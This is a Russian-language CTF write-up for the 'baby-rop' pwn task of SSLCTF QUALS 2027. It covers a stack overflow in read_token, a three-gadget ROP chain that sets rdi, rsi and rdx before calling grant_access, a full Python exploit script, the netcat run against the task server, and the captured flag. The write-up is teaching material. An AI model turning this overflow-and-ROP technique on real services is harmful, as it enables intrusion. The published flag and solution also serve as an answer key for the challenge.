---
title: "baby-rop"
ctf: "SSLCTF QUALS 2027"
date: 2026-11-28
category: pwn
difficulty: easy
points: 1000
flag_format: "SSL_CTF{...}"
author: "anci31d"
---

# baby-rop

## Summary

ELF64 без PIE и без canary: `read_token` читает `0x100` байт в буфер на `0x40`. Win-функция
`grant_access` открывает `flag.txt`, но требует три конкретных аргумента в регистрах
(`rdi`, `rsi`, `rdx`), поэтому адрес возврата перезаписывается короткой ROP-цепочкой из трёх
`pop`-гаджетов, зашитых в сам бинарник. Удалённый сервис: `nc task.sslctf.ru 20002`.

## Solution

### Шаг 1: разобраться в цели и найти гаджеты

`grant_access` (`0x4011b1`) открывает и печатает `flag.txt`, но сначала сверяет три аргумента:

```text
cmp QWORD PTR [rbp-0x98], 0x1337      ; rdi должен быть 0x1337
cmp QWORD PTR [rbp-0xa0], 0xc0ffee    ; rsi должен быть 0xc0ffee
cmp QWORD PTR [rbp-0xa8], 0xdeadbeef  ; rdx должен быть 0xdeadbeef
```

При несовпадении вызывается `deny()`; при совпадении — `open("flag.txt")`, `read` до `0x80`
байт и `write` в stdout. Сразу после финального `ret` функции `main` в бинарнике лежат три
готовых гаджета-заглушки:

| гаджет | адрес |
| --- | --- |
| `pop rdi ; ret` | `0x40131f` |
| `pop rsi ; ret` | `0x401321` |
| `pop rdx ; ret` | `0x401323` |

### Шаг 2: собрать цепочку

`read_token` (`0x40129c`) выделяет `0x40` байт на `[rbp-0x40]` и читает туда `0x100` байт —
классическое переполнение стека. Цепочка заполняет `rdi`, `rsi`, `rdx` и прыгает в
`grant_access`:

```python
#!/usr/bin/env python3
import struct, sys

def p64(x):
    return struct.pack("<Q", x)

payload = b"A" * 72        # буфер 0x40 + сохранённый rbp
payload += p64(0x40131F)   # pop rdi ; ret
payload += p64(0x1337)
payload += p64(0x401321)   # pop rsi ; ret
payload += p64(0xC0FFEE)
payload += p64(0x401323)   # pop rdx ; ret
payload += p64(0xDEADBEEF)
payload += p64(0x4011B1)   # grant_access

sys.stdout.buffer.write(payload)
```

Запуск против удалённого сервиса:

```console
$ python3 exploit.py | nc task.sslctf.ru 20002
relay 8 // signature check
token: token saved: AAAA...
SSL_CTF{c4ll1ngc0nv3nt10n}
```

`grant_access` завершается через `_exit(0)` после печати флага, так что завершающий
трамплин в цепочке не нужен.

## Flag

```
SSL_CTF{c4ll1ngc0nv3nt10n}
```

[← К райтапам SSLCTF QUALS 2027](README.md)
